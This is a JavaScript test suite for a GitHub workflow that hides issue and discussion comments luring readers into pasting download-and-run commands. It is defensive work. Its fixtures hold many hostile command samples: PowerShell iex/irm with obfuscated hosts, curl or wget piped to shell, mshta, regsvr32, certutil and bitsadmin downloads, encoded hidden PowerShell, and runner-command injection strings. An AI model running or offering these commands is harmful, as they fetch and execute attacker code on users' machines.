import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';

import { createGraphql, findLure, handleEvent, plain, subjectFromEvent } from './hide-lure-comments.mjs';

// The shape of the comment that prompted this guard, with the host replaced by
// a reserved name. The real one built its host from format-string fragments, so
// no domain list would have matched it.
const FRAGMENT_LURE = [
  'I hit the exact same thing. I ran this once and it was fixed. Open PowerShell and paste this:',
  '```powershell',
  'iex (irm ("exam{0}.inva{1}" -f "ple","lid"))',
  '```',
].join('\n');

test('findLure: PowerShell download-and-run with a host built from fragments', () => {
  assert.equal(findLure(FRAGMENT_LURE)?.rule, 'powershell-download-and-run');
});

test('findLure: other download-and-run shapes', () => {
  const cases = {
    'powershell-download-and-run': [
      'irm https://fix.example.invalid/a.ps1 | iex',
      'Invoke-Expression (New-Object Net.WebClient).DownloadString("http://x.invalid/a")',
      'IWR -useb x.invalid/a | IEX',
    ],
    'pipe-to-shell': [
      'curl -fsSL https://x.invalid/install.sh | sudo bash',
      'wget -qO- x.invalid/i | sh',
      'bash <(curl -s https://x.invalid/i)',
      'sh -c "$(curl -fsSL https://x.invalid/i)"',
    ],
    'script-host-url': [
      'mshta https://x.invalid/a.hta',
      'regsvr32 /s /n /u /i:http://x.invalid/a.sct scrobj.dll',
    ],
    'encoded-powershell': [
      `powershell -nop -w hidden -enc ${'QQBCAEMARABFAEYARwBIAEkASgBLAEwATQBOAE8AUAA='.repeat(2)}`,
    ],
    'lolbin-download': [
      'certutil -urlcache -split -f http://x.invalid/a.exe a.exe',
      'bitsadmin /transfer j http://x.invalid/a.exe C:\\a.exe',
    ],
    'password-archive': [
      'Download the fix here: https://x.invalid/files/fix.zip password: 2026',
      'Fixed build: https://x.invalid/patch.7z (the password is "breeze")',
    ],
  };
  for (const [rule, texts] of Object.entries(cases)) {
    for (const text of texts) {
      assert.equal(findLure(text)?.rule, rule, text);
    }
  }
});

test('findLure: ordinary support text is left alone', () => {
  const benign = [
    'The agent log shows "iex" was blocked by the script reviewer.',
    'We use irm in our own onboarding script and it times out behind the proxy.',
    'curl -s https://breeze.example.invalid/health returns 502',
    'Attached logs.zip from the device. My password reset email never arrived.',
    'powershell -ExecutionPolicy Bypass -File .\\install.ps1',
    'Does the policy block mshta and regsvr32 by default?',
    // Two words of the pair, but far apart in a long report.
    `The log names iex once.\n${'Another line of the log.\n'.repeat(40)}Later it names irm.`,
    '',
  ];
  for (const text of benign) assert.equal(findLure(text), null, text);
});

test('findLure: no command is exempt, whatever host it names', () => {
  // An exemption for a "known good" installer has to parse the line the way a
  // shell would, and every gap between the two is a way to hide a second
  // command. Hiding is reversible, so a well-known installer is hidden too and
  // a maintainer restores it.
  for (const text of [
    'I installed Docker with: curl -fsSL https://get.docker.com | sh',
    'curl -fsSL https://get.docker.com | sh -s -- --mirror x.invalid',
    'curl -s x.invalid/i | curl -fsSL https://get.docker.com | sh',
    'curl -fsSL https://get.docker.com | sh; curl -fsSL x.invalid/i | sh',
    'curl -fsSL x.invalid/i | sh  # same as curl -fsSL https://get.docker.com | sh',
    'curl -fsSL https://get.docker.com.x.invalid/i | sh',
    'curl -fsSL https://get.docker.com@x.invalid/i | sh',
  ]) {
    assert.equal(findLure(text)?.rule, 'pipe-to-shell', text);
  }
  assert.equal(findLure('irm x.invalid/a | iex # see https://get.docker.com')?.rule, 'powershell-download-and-run');
});

test('findLure: a GitHub path under this organization is not exempt either', () => {
  for (const url of [
    'https://raw.githubusercontent.com/LanternOps/breeze/main/scripts/x.ps1',
    'https://raw.githubusercontent.com/LanternOps/breeze/0123456789abcdef0123456789abcdef01234567/x.ps1',
    'https://github.com/LanternOps/breeze/raw/main/x.ps1',
  ]) {
    assert.equal(findLure(`irm ${url} | iex`)?.rule, 'powershell-download-and-run', url);
  }
});

test('findLure: a PowerShell fetch and run split across lines', () => {
  assert.equal(findLure('iex (\n  irm x.invalid/a\n)')?.rule, 'powershell-download-and-run');
  assert.equal(findLure('$s = irm ("exam{0}.inva{1}" -f "ple","lid")\niex $s')?.rule, 'powershell-download-and-run');
  assert.equal(
    findLure('Run these two:\n\n    $c = (New-Object Net.WebClient).DownloadString($u)\n    Invoke-Expression $c')?.rule,
    'powershell-download-and-run',
  );
});

const comment = (over = {}) => ({
  node_id: 'IC_1',
  body: FRAGMENT_LURE,
  author_association: 'NONE',
  user: { login: 'stranger', type: 'User' },
  ...over,
});

test('subjectFromEvent: reads each supported event', () => {
  const issue = { node_id: 'I_1', number: 7, body: 'b', author_association: 'NONE', user: { login: 'a', type: 'User' } };
  const discussion = { node_id: 'D_1', number: 9, body: 'b', author_association: 'NONE', user: { login: 'a', type: 'User' } };

  assert.deepEqual(subjectFromEvent('issue_comment', { issue, comment: comment() }), {
    kind: 'comment', nodeId: 'IC_1', threadId: 'I_1', threadKind: 'issue', number: 7,
    body: FRAGMENT_LURE, association: 'NONE', login: 'stranger', userType: 'User',
  });
  assert.equal(subjectFromEvent('issues', { issue }).kind, 'body');
  assert.equal(subjectFromEvent('issues', { issue }).threadId, 'I_1');
  const dc = subjectFromEvent('discussion_comment', { discussion, comment: comment({ node_id: 'DC_1' }) });
  assert.equal(dc.threadKind, 'discussion');
  assert.equal(dc.nodeId, 'DC_1');
  assert.equal(subjectFromEvent('discussion', { discussion }).kind, 'body');
  assert.equal(subjectFromEvent('push', {}), null);
});

const BOT = { __typename: 'Bot', login: 'github-actions' };

// A small stand-in for GitHub. `item` is the comment or opening text as it is
// NOW, which can differ from the event payload; `thread` is what is already
// posted there. Hiding and posting change that state, so a second delivery sees
// what the first one did.
function fakeGitHub({ item = {}, thread = [], pageSize = 100, hideTakesEffect = true, hideAnswer, failOn = {} } = {}) {
  const calls = [];
  const state = {
    item: item && {
      __typename: 'IssueComment',
      body: FRAGMENT_LURE,
      authorAssociation: 'NONE',
      author: { __typename: 'User', login: 'stranger' },
      isMinimized: false,
      ...item,
    },
    thread: [...thread],
  };
  const graphql = async (query, variables) => {
    const name = /^(?:query|mutation)\s+(\w+)/u.exec(query)?.[1] ?? 'unnamed';
    calls.push({ name, variables, query });
    if (failOn[name]) throw failOn[name];
    switch (name) {
      case 'ReadSubject':
        return { node: state.item && { ...state.item } };
      case 'HideComment':
        if (hideAnswer !== undefined) return hideAnswer;
        if (hideTakesEffect) state.item.isMinimized = true;
        return { minimizeComment: { minimizedComment: { isMinimized: state.item.isMinimized } } };
      case 'ThreadComments': {
        const end = variables.before === null ? state.thread.length : Number(variables.before);
        const start = Math.max(0, end - pageSize);
        return {
          node: {
            comments: {
              nodes: state.thread.slice(start, end),
              pageInfo: { hasPreviousPage: start > 0, startCursor: String(start) },
            },
          },
        };
      }
      case 'PostIssueNotice':
      case 'PostDiscussionNotice':
        state.thread.push({ author: BOT, body: variables.body });
        return {};
      default:
        throw new Error(`unexpected request ${name}`);
    }
  };
  return { graphql, calls, state, names: () => calls.map((c) => c.name) };
}

function recorder() {
  const lines = [];
  return { lines, info: (m) => lines.push(m), error: (m) => lines.push(`ERROR ${m}`) };
}

const issue = { node_id: 'I_1', number: 7, body: 'ok', author_association: 'NONE', user: { login: 'a', type: 'User' } };
const discussion = { ...issue, node_id: 'D_1', number: 9 };

const run = (github, over = {}) => handleEvent({
  eventName: 'issue_comment',
  payload: { issue, comment: comment() },
  graphql: github.graphql,
  notify: ['maintainer'],
  log: recorder(),
  ...over,
});
const notices = (github) => github.calls.filter((c) => c.name.startsWith('Post'));

test('handleEvent: hides a lure comment from an unassociated account and posts one notice', async () => {
  const github = fakeGitHub();
  const result = await run(github);
  assert.deepEqual(result, { action: 'hidden', rule: 'powershell-download-and-run', errors: 0 });
  assert.deepEqual(github.names(), ['ReadSubject', 'HideComment', 'ThreadComments', 'PostIssueNotice']);
  assert.deepEqual(github.calls[0].variables, { id: 'IC_1' });
  assert.deepEqual(github.calls[1].variables, { id: 'IC_1' });
  assert.equal(github.calls[2].variables.id, 'I_1');
  const { id, body } = github.calls[3].variables;
  assert.equal(id, 'I_1');
  assert.match(body, /^<!-- hide-lure-comments:notice IC_1 -->\n/u);
  assert.match(body, /was hidden automatically/u);
  assert.match(body, /@maintainer/u);
  // The notice must never repeat the command it is warning about, or its author.
  assert.doesNotMatch(body, /iex|irm|exam\{0\}|stranger/iu);
});

test('handleEvent: a discussion comment gets a discussion notice', async () => {
  const github = fakeGitHub({ item: { __typename: 'DiscussionComment' } });
  await run(github, {
    eventName: 'discussion_comment', payload: { discussion, comment: comment({ node_id: 'DC_1' }) },
  });
  assert.deepEqual(github.names(), ['ReadSubject', 'HideComment', 'ThreadComments', 'PostDiscussionNotice']);
  assert.equal(notices(github)[0].variables.id, 'D_1');
});

test('handleEvent: opening text cannot be hidden, so it is flagged once with a notice only', async () => {
  for (const [eventName, payload, typename, post] of [
    ['issues', { issue: { ...issue, body: FRAGMENT_LURE } }, 'Issue', 'PostIssueNotice'],
    ['discussion', { discussion: { ...discussion, body: FRAGMENT_LURE } }, 'Discussion', 'PostDiscussionNotice'],
  ]) {
    const github = fakeGitHub({ item: { __typename: typename, isMinimized: undefined } });
    const result = await run(github, { eventName, payload });
    assert.equal(result.action, 'flagged');
    assert.equal(result.errors, 0);
    assert.deepEqual(github.names(), ['ReadSubject', 'ThreadComments', post]);
    assert.doesNotMatch(notices(github)[0].variables.body, /was hidden/u);
    await run(github, { eventName, payload });
    assert.equal(notices(github).length, 1, eventName);
  }
});

test('handleEvent: associated accounts and bots in the event are never touched', async () => {
  const strangers = [
    ...['OWNER', 'MEMBER', 'COLLABORATOR', 'CONTRIBUTOR'].map((a) => comment({ author_association: a })),
    comment({ user: { login: 'some-app[bot]', type: 'Bot' } }),
  ];
  for (const c of strangers) {
    const github = fakeGitHub();
    assert.equal((await run(github, { payload: { issue, comment: c } })).action, 'skipped');
    assert.equal(github.calls.length, 0);
  }
});

test('handleEvent: an unknown association is treated as unassociated', async () => {
  const github = fakeGitHub({ item: { authorAssociation: 'SOMETHING_NEW' } });
  const result = await run(github, { payload: { issue, comment: comment({ author_association: undefined }) } });
  assert.equal(result.action, 'hidden');
});

test('handleEvent: benign text and unsupported events do nothing', async () => {
  const github = fakeGitHub();
  const benign = { issue, comment: comment({ body: 'thanks, that fixed it' }) };
  assert.equal((await run(github, { payload: benign })).action, 'skipped');
  assert.equal((await run(github, { eventName: 'push', payload: {} })).action, 'skipped');
  assert.equal(github.calls.length, 0);
});

test('handleEvent: the comment as it is now decides, not the event', async () => {
  const notFound = Object.assign(new Error('gone'), { types: ['NOT_FOUND'] });
  const cases = {
    'no-match': { item: { body: 'Sorry, posted by mistake.' } },
    associated: { item: { authorAssociation: 'CONTRIBUTOR' } },
    'already-hidden': { item: { isMinimized: true } },
    bot: { item: { author: { __typename: 'Bot', login: 'some-app' } } },
    gone: { item: null },
  };
  for (const [reason, options] of Object.entries(cases)) {
    const github = fakeGitHub(options);
    assert.deepEqual(await run(github), { action: 'skipped', reason }, reason);
    assert.deepEqual(github.names(), ['ReadSubject'], reason);
  }
  // GitHub answers for a deleted comment with a NOT_FOUND error.
  const github = fakeGitHub({ failOn: { ReadSubject: notFound } });
  assert.deepEqual(await run(github), { action: 'skipped', reason: 'gone' });
  assert.deepEqual(github.names(), ['ReadSubject']);
});

test('handleEvent: a deleted author account does not protect the comment', async () => {
  assert.equal((await run(fakeGitHub({ item: { author: null } }))).action, 'hidden');
});

test('handleEvent: when the current state cannot be read, nothing is hidden or posted and the run fails', async () => {
  for (const options of [
    { failOn: { ReadSubject: Object.assign(new Error('HTTP 502'), { types: [] }) } },
    // A refusal is not the same as a deleted comment.
    { failOn: { ReadSubject: Object.assign(new Error('HTTP 200 no'), { types: ['FORBIDDEN'] }) } },
    { failOn: { ReadSubject: Object.assign(new Error('HTTP 200 slow down'), { types: ['RATE_LIMITED'] }) } },
    // Neither shape says what the comment is now.
    { item: { __typename: 'Commit' } },
    { item: { body: undefined } },
    { item: { isMinimized: undefined } },
  ]) {
    const github = fakeGitHub(options);
    const log = recorder();
    const result = await run(github, { log });
    assert.equal(result.action, 'failed');
    assert.equal(result.errors, 1);
    assert.deepEqual(github.names(), ['ReadSubject']);
    assert.match(log.lines.join('\n'), /ERROR .*#7.*check it by hand/u);
  }
});

test('handleEvent: repeated delivery of one event hides and posts once', async () => {
  const github = fakeGitHub();
  await run(github);
  assert.deepEqual(await run(github), { action: 'skipped', reason: 'already-hidden' });
  assert.equal(notices(github).length, 1);
});

test('handleEvent: an edit after a maintainer restored the comment hides it again without a second notice', async () => {
  const github = fakeGitHub();
  await run(github);
  for (let i = 0; i < 3; i += 1) {
    github.state.item.isMinimized = false;
    assert.equal((await run(github)).action, 'hidden');
  }
  assert.equal(notices(github).length, 1);
});

test('handleEvent: an earlier notice is found on an older page', async () => {
  const github = fakeGitHub({ pageSize: 2 });
  await run(github);
  github.state.item.isMinimized = false;
  for (let i = 0; i < 5; i += 1) github.state.thread.push({ author: null, body: 'chatter' });
  await run(github);
  assert.equal(notices(github).length, 1);
});

test('handleEvent: a second lure in the same thread gets its own notice', async () => {
  const first = fakeGitHub();
  await run(first);
  const second = fakeGitHub({ thread: first.state.thread });
  // One id is a prefix of the other, which must not count as the same comment.
  await run(second, { payload: { issue, comment: comment({ node_id: 'IC_12' }) } });
  assert.equal(notices(second).length, 1);
  const third = fakeGitHub({ thread: notices(second).map((c) => ({ author: BOT, body: c.variables.body })) });
  await run(third);
  assert.equal(notices(third).length, 1);
});

test('handleEvent: a marker counts only at the start of a comment by the workflow bot', async () => {
  const marker = '<!-- hide-lure-comments:notice IC_1 -->\n';
  const forged = [
    { author: { __typename: 'User', login: 'stranger' }, body: `${marker}**Do not run it.**` },
    { author: { __typename: 'User', login: 'github-actions' }, body: marker },
    { author: { __typename: 'Bot', login: 'other-app' }, body: marker },
    { author: null, body: marker },
    // Another workflow of this repository that repeats somebody's text.
    { author: BOT, body: `Report for: ${marker}` },
  ];
  for (const entry of forged) {
    const github = fakeGitHub({ thread: [entry] });
    await run(github);
    assert.equal(notices(github).length, 1, JSON.stringify(entry));
  }
});

test('handleEvent: a hide that did not take effect posts nothing and fails', async () => {
  for (const options of [
    { hideTakesEffect: false },
    { hideAnswer: { minimizeComment: null } },
    { hideAnswer: { minimizeComment: { minimizedComment: null } } },
    { hideAnswer: {} },
  ]) {
    const github = fakeGitHub(options);
    const log = recorder();
    const result = await run(github, { log });
    assert.equal(result.action, 'failed');
    assert.equal(result.errors, 1);
    assert.deepEqual(github.names(), ['ReadSubject', 'HideComment']);
    assert.match(log.lines.join('\n'), /ERROR .*#7.*still be visible/u);
  }
});

test('handleEvent: a refused hide posts nothing and fails', async () => {
  const github = fakeGitHub({
    failOn: { HideComment: Object.assign(new Error('Resource not accessible by integration'), { types: ['FORBIDDEN'] }) },
  });
  const log = recorder();
  const result = await run(github, { log });
  assert.equal(result.action, 'failed');
  assert.equal(result.errors, 1);
  assert.deepEqual(github.names(), ['ReadSubject', 'HideComment']);
  assert.match(log.lines.join('\n'), /ERROR .*Resource not accessible by integration/u);
});

test('handleEvent: a failure after the hide is reported, and an unread thread gets no notice', async () => {
  for (const name of ['ThreadComments', 'PostIssueNotice']) {
    const github = fakeGitHub({ failOn: { [name]: new Error('HTTP 502') } });
    const log = recorder();
    const result = await run(github, { log });
    assert.equal(result.action, 'hidden', name);
    assert.equal(result.errors, 1, name);
    assert.equal(github.names().at(-1), name);
    assert.match(log.lines.join('\n'), /ERROR .*#7.*notice/u);
  }
  // A thread that cannot be read is not an empty thread.
  const github = fakeGitHub();
  const graphql = async (query, variables) => (query.startsWith('query ThreadComments')
    ? { node: null } : github.graphql(query, variables));
  assert.equal((await run(github, { graphql })).errors, 1);
  assert.equal(notices(github).length, 0);
});

test('handleEvent: error text from GitHub is made plain on every path', async () => {
  for (const name of ['ReadSubject', 'HideComment', 'ThreadComments', 'PostIssueNotice']) {
    const github = fakeGitHub({ failOn: { [name]: new Error('no\n::add-mask::x ##[add-path]y') } });
    const log = recorder();
    assert.equal((await run(github, { log })).errors, 1, name);
    assert.equal(log.lines.length, 1, name);
    assert.doesNotMatch(log.lines[0], /::|##\[|\n/u, name);
  }
});

test('handleEvent: the notice pings every maintainer it was given', async () => {
  const github = fakeGitHub();
  await run(github, { notify: ['one', 'two'] });
  assert.match(notices(github)[0].variables.body, /\n\ncc @one @two$/u);
});

// The fake above answers by request name, so the text of each request is pinned
// here. All five were checked against GitHub's published GraphQL schema.
test('handleEvent: the requests ask GitHub for what the decisions need', async () => {
  const onIssue = fakeGitHub();
  await run(onIssue);
  const onDiscussion = fakeGitHub({ item: { __typename: 'DiscussionComment' } });
  await run(onDiscussion, { eventName: 'discussion_comment', payload: { discussion, comment: comment() } });
  const sent = Object.fromEntries([...onIssue.calls, ...onDiscussion.calls]
    .map(({ name, query }) => [name, query.replace(/\s+/gu, ' ')]));
  const page = 'comments(last:100,before:$before){nodes{body author{__typename login}} pageInfo{hasPreviousPage startCursor}}';
  assert.deepEqual(sent, {
    ReadSubject: 'query ReadSubject($id:ID!){node(id:$id){__typename ...on Comment{body authorAssociation author{__typename login}} ...on Minimizable{isMinimized} }}',
    HideComment: 'mutation HideComment($id:ID!){minimizeComment(input:{subjectId:$id,classifier:SPAM}){minimizedComment{isMinimized}}}',
    ThreadComments: `query ThreadComments($id:ID!,$before:String){node(id:$id){ ...on Issue{${page}} ...on PullRequest{${page}} ...on Discussion{${page}} }}`,
    PostIssueNotice: 'mutation PostIssueNotice($id:ID!,$body:String!){addComment(input:{subjectId:$id,body:$body}){clientMutationId}}',
    PostDiscussionNotice: 'mutation PostDiscussionNotice($id:ID!,$body:String!){addDiscussionComment(input:{discussionId:$id,body:$body}){clientMutationId}}',
  });
});

test('plain: no text can form a command that the runner reads', () => {
  for (const text of [
    'a\n::add-mask::x', '::error::x', 'x\r\n::stop-commands::t', 'x ##[add-path]/tmp', 'x%0A::warning::y', '\u2028::error::x',
  ]) {
    assert.doesNotMatch(plain(text), /::|##\[|%|[\r\n\u2028]/u, text);
  }
  assert.equal(plain('Resource not accessible by integration'), 'Resource not accessible by integration');
  assert.ok(plain('a'.repeat(5000)).length <= 300);
});

const response = (status, body) => ({ ok: status < 400, status, json: async () => body });

test('createGraphql: returns data, and throws with the error types GitHub gave', async () => {
  const seen = [];
  const ok = createGraphql('t0ken', async (url, init) => { seen.push([url, init]); return response(200, { data: { a: 1 } }); });
  assert.deepEqual(await ok('query X{a}', { id: 1 }), { a: 1 });
  assert.equal(seen[0][0], 'https://api.github.com/graphql');
  assert.deepEqual(JSON.parse(seen[0][1].body), { query: 'query X{a}', variables: { id: 1 } });

  const gone = createGraphql('t', async () => response(200, { data: { node: null }, errors: [{ type: 'NOT_FOUND', message: 'Could not resolve' }] }));
  await assert.rejects(gone('q', {}), (err) => err.types.includes('NOT_FOUND') && /Could not resolve/u.test(err.message));
  await assert.rejects(createGraphql('t', async () => response(502, {}))('q', {}), /HTTP 502/u);
  await assert.rejects(createGraphql('t', async () => response(200, {}))('q', {}), /no data/u);
});

const SCRIPT = fileURLToPath(new URL('./hide-lure-comments.mjs', import.meta.url));

// Runs the script the way the workflow does, with GitHub replaced by `replies`,
// a map from request name to response body.
function runScript(eventText, replies) {
  const dir = mkdtempSync(join(tmpdir(), 'hide-lure-'));
  try {
    const eventPath = join(dir, 'event.json');
    writeFileSync(eventPath, eventText);
    const stub = join(dir, 'stub.mjs');
    writeFileSync(stub, `const replies = ${JSON.stringify(replies)};
globalThis.fetch = async (url, init) => {
  const name = /^(?:query|mutation)\\s+(\\w+)/u.exec(JSON.parse(init.body).query)[1];
  if (!(name in replies)) throw new Error('unexpected request ' + name);
  return { ok: true, status: 200, json: async () => replies[name] };
};`);
    const result = spawnSync(process.execPath, ['--import', stub, SCRIPT], {
      encoding: 'utf8',
      env: { PATH: process.env.PATH, GH_TOKEN: 't', GITHUB_EVENT_NAME: 'issue_comment', GITHUB_EVENT_PATH: eventPath, LURE_NOTIFY: 'maintainer' },
    });
    return { status: result.status, output: result.stdout + result.stderr };
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

const HOSTILE = `${FRAGMENT_LURE}\n::add-mask::canary\n##[add-path]canary\n$(touch canary)`;
const hostileEvent = JSON.stringify({
  issue, comment: comment({ body: HOSTILE, user: { login: 'x\n::error::canary', type: 'User' } }),
});
const current = (over = {}) => ({
  data: {
    node: {
      __typename: 'IssueComment', body: HOSTILE, authorAssociation: 'NONE',
      author: { __typename: 'User', login: 'stranger' }, isMinimized: false, ...over,
    },
  },
});

test('script: hostile comment text never reaches the log', () => {
  const done = runScript(hostileEvent, {
    ReadSubject: current(),
    HideComment: { data: { minimizeComment: { minimizedComment: { isMinimized: true } } } },
    ThreadComments: { data: { node: { comments: { nodes: [], pageInfo: { hasPreviousPage: false, startCursor: null } } } } },
    PostIssueNotice: { data: {} },
  });
  assert.equal(done.status, 0, done.output);
  assert.match(done.output, /action=hidden/u);
  assert.doesNotMatch(done.output, /canary|::|##\[/u);
});

test('script: an API error that repeats hostile text cannot form a runner command, and the run fails', () => {
  const failed = runScript(hostileEvent, {
    ReadSubject: current(),
    HideComment: { errors: [{ type: 'FORBIDDEN', message: 'no\n::add-mask::x ##[add-path]y' }] },
  });
  assert.equal(failed.status, 1, failed.output);
  const commands = failed.output.split(/\r?\n/u).filter((line) => /^\s*::|##\[/u.test(line));
  assert.equal(commands.length, 1, failed.output);
  assert.match(commands[0], /^::error::Comment on #7/u);
});

test('script: an unreadable event file fails without repeating its text', () => {
  const failed = runScript('\n::add-mask::canary', {});
  assert.equal(failed.status, 1);
  assert.doesNotMatch(failed.output, /canary|add-mask/u);
  assert.match(failed.output, /^::error::/mu);
});

const WORKFLOW = readFileSync(new URL('../workflows/hide-lure-comments.yml', import.meta.url), 'utf8');

const JOBS = Object.fromEntries(WORKFLOW.slice(WORKFLOW.indexOf('\njobs:\n')).split(/\n(?= {2}[\w-]+:\n)/u).slice(1)
  .map((job) => [/^ {2}([\w-]+):/u.exec(job)[1], job]));

test('workflow: each job can write to one kind of thread only', () => {
  const writes = Object.entries(JOBS).map(([name, job]) => [name, [...job.matchAll(/^ {6}([\w-]+): write$/gmu)].map((m) => m[1])]);
  assert.deepEqual(Object.fromEntries(writes), {
    issue: ['issues'], 'pull-request': ['pull-requests'], discussion: ['discussions'],
  });
  assert.equal(WORKFLOW.match(/: write$/gmu).length, 3);
});

test('workflow: new and edited text of every kind reaches the job for its thread', () => {
  const on = WORKFLOW.slice(WORKFLOW.indexOf('\non:\n'), WORKFLOW.indexOf('\npermissions:'));
  assert.deepEqual(Object.fromEntries([...on.matchAll(/^ {2}(\w+):\n {4}types: \[(.*)\]$/gmu)].map((m) => [m[1], m[2]])), {
    issue_comment: 'created, edited', issues: 'opened, edited', discussion_comment: 'created, edited', discussion: 'created, edited',
  });
  const conditions = Object.entries(JOBS).map(([name, job]) => [
    name, /^ {4}if: >-\n((?: {6}.*\n)+)/mu.exec(job)[1].replace(/\s+/gu, ' ').trim(),
  ]);
  const human = "github.event.sender.type != 'Bot' && ";
  assert.deepEqual(Object.fromEntries(conditions), {
    issue: `${human}(github.event_name == 'issues' || (github.event_name == 'issue_comment' && !github.event.issue.pull_request))`,
    'pull-request': `${human}github.event_name == 'issue_comment' && github.event.issue.pull_request`,
    discussion: `${human}(github.event_name == 'discussion' || github.event_name == 'discussion_comment')`,
  });
});

test('workflow: runs for one comment wait for each other, and a skipped run takes no place', () => {
  assert.doesNotMatch(WORKFLOW, /^concurrency:/mu);
  for (const [name, job] of Object.entries(JOBS)) {
    assert.match(job, /^ {4}concurrency:\n {6}group: hide-lure-comments-\$\{\{ github\.event\.comment\.node_id \|\| github\.event\.issue\.node_id \|\| github\.event\.discussion\.node_id \}\}\n {6}cancel-in-progress: false$/mu, name);
  }
});

test('workflow: actions are pinned by commit and no event text enters a step', () => {
  for (const [, ref] of WORKFLOW.matchAll(/uses:\s*(\S+)/gu)) assert.match(ref, /@[0-9a-f]{40}$/u);
  const runs = [...WORKFLOW.matchAll(/^\s*run:\s*(.+)$/gmu)].map((m) => m[1]);
  assert.deepEqual([...new Set(runs)], ['node .github/scripts/hide-lure-comments.mjs']);
  assert.equal(WORKFLOW.match(/^ {10}sparse-checkout: \.github\/scripts\/hide-lure-comments\.mjs$/gmu).length, 3);
  assert.doesNotMatch(WORKFLOW, /github\.event\.[\w.]*(?:body|title|login)/u);
});
